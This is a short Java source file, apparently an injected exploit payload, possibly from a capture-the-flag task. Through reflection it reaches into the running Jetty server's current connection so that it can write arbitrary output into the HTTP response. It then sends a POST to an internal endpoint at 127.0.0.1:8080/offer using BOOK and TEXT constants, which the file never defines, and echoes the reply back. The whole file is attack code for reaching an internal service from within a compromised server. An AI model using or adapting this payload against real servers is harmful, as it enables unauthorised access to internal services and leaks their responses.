import java.net.*;
import java.net.http.*;
import java.nio.charset.StandardCharsets;
import java.time.Duration;

public class Offer {
  static void echo(String s) throws Exception {
    Object c = Class.forName("org.eclipse.jetty.server.HttpConnection").getMethod("getCurrentConnection").invoke(null);
    Object r = c.getClass().getMethod("getHttpChannel").invoke(c);
    r = r.getClass().getMethod("getResponse").invoke(r);
    Object out = r.getClass().getMethod("getOutputStream").invoke(r);
    out.getClass().getMethod("write", byte[].class).invoke(out, (Object)s.getBytes());
    out.getClass().getMethod("flush").invoke(out);
  }
  public static void open() throws Exception {
    String body = "book=" + BOOK + "&text=" + java.net.URLEncoder.encode(TEXT, StandardCharsets.UTF_8);
    HttpRequest req = HttpRequest.newBuilder(URI.create("http://127.0.0.1:8080/offer"))
      .timeout(Duration.ofSeconds(5L))
      .header("Content-Type", "application/x-www-form-urlencoded")
      .POST(HttpRequest.BodyPublishers.ofString(body)).build();
    echo(HttpClient.newHttpClient().send(req, HttpResponse.BodyHandlers.ofString()).body());
  }
}
